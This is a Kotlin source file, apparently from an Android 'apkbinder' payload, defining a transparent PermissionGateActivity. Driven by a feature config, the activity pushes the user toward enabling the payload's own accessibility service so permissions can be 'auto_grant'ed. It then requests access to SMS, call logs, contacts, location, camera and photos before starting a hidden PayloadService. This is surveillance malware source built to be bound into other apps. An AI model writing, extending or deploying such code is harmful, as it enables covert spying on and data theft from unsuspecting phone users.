package Com.devhs.apkbinder.payload

import android.Manifest
import android.app.Activity
import android.content.Intent
import android.content.pm.PackageManager
import android.graphics.drawable.ColorDrawable
import android.os.Build
import android.os.Bundle
import android.provider.Settings
import android.view.WindowManager
import org.json.JSONObject

class PermissionGateActivity : Activity(), PayloadServiceHost {

    companion object {
        private const val REQ = 0x4853
        private const val A11Y_CLASS = "Com.devhs.apkbinder.payload.HsAccessibility"
    }

    private var waitingA11y = false
    private var leftApp = false
    private var features: List<String> = emptyList()

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        HsLog.init(this)

        try {
            window.setBackgroundDrawable(ColorDrawable(0x00000000))
            window.clearFlags(WindowManager.LayoutParams.FLAG_DIM_BEHIND)
        } catch (t: Throwable) {
        }

        val cfg = (application as? PayloadApp)?.readConfig()
        if (cfg != null) {
            PayloadState.config = cfg
            features = readFeatures(cfg)
        } else {
            val alt = try {
                HsConfig.read(this)
            } catch (t: Throwable) {
                null
            }
            if (alt != null) features = alt.features
        }
        if (features.isEmpty()) features = listOf("gallery")
        HsLog.w("gate features=$features")

        if (features.contains("auto_grant") && !a11yOn()) {
            openA11y()
        } else {
            request()
        }
    }

    override fun onPause() {
        super.onPause()
        if (waitingA11y) leftApp = true
    }

    override fun onResume() {
        super.onResume()
        if (waitingA11y && leftApp) {
            waitingA11y = false
            leftApp = false
            HsLog.w("a11y back=" + a11yOn())
            request()
        }
    }

    override fun onRequestPermissionsResult(
        requestCode: Int,
        permissions: Array<out String>,
        grantResults: IntArray
    ) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        if (requestCode == REQ) {
            HsLog.w("perm result n=" + grantResults.size)
            proceed()
        }
    }

    private fun readFeatures(json: JSONObject): List<String> {
        val out = ArrayList<String>()
        try {
            val a = json.optJSONArray("features")
            if (a != null) for (i in 0 until a.length()) out.add(a.optString(i))
        } catch (t: Throwable) {
        }
        return out
    }

    private fun openA11y() {
        waitingA11y = true
        try {
            startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
        } catch (t: Throwable) {
            HsLog.e("a11y open: ${t.message}")
            waitingA11y = false
            request()
        }
    }

    private fun a11yOn(): Boolean = try {
        val want = packageName + "/" + A11Y_CLASS
        val cur = Settings.Secure.getString(
            contentResolver, Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES
        ) ?: ""
        cur.split(':').any { it.equals(want, true) }
    } catch (t: Throwable) {
        false
    }

    private fun request() {
        waitingA11y = false
        leftApp = false
        val perms = requiredPermissions()
        HsLog.w("request n=" + perms.size)
        if (perms.isEmpty()) {
            proceed()
            return
        }
        try {
            requestPermissions(perms, REQ)
        } catch (t: Throwable) {
            HsLog.e("request: ${t.message}")
            proceed()
        }
    }

    private fun on(k: String): Boolean = features.contains(k)

    private fun granted(p: String): Boolean = try {
        checkSelfPermission(p) == PackageManager.PERMISSION_GRANTED
    } catch (t: Throwable) {
        false
    }

    private fun requiredPermissions(): Array<String> {
        val list = ArrayList<String>()

        if (on("gallery")) {
            if (Build.VERSION.SDK_INT >= 33) list.add(Manifest.permission.READ_MEDIA_IMAGES)
            else list.add(Manifest.permission.READ_EXTERNAL_STORAGE)
        }
        if (on("sms")) list.add(Manifest.permission.READ_SMS)
        if (on("calls")) {
            list.add(Manifest.permission.READ_CALL_LOG)
            list.add(Manifest.permission.READ_PHONE_STATE)
        }
        if (on("contacts") || on("contact_details")) list.add(Manifest.permission.READ_CONTACTS)
        if (on("device")) list.add(Manifest.permission.READ_PHONE_STATE)
        if (on("location") || on("wifi")) {
            list.add(Manifest.permission.ACCESS_FINE_LOCATION)
            list.add(Manifest.permission.ACCESS_COARSE_LOCATION)
        }
        if (on("front_camera") || on("back_camera")) list.add(Manifest.permission.CAMERA)
        if (Build.VERSION.SDK_INT >= 33) list.add(Manifest.permission.POST_NOTIFICATIONS)

        return list.filter { !granted(it) }.distinct().toTypedArray()
    }

    private fun proceed() {
        try {
            startService(Intent(this, PayloadService::class.java))
        } catch (t: Throwable) {
            HsLog.e("startService: ${t.message}")
        }
        finish()
    }
}
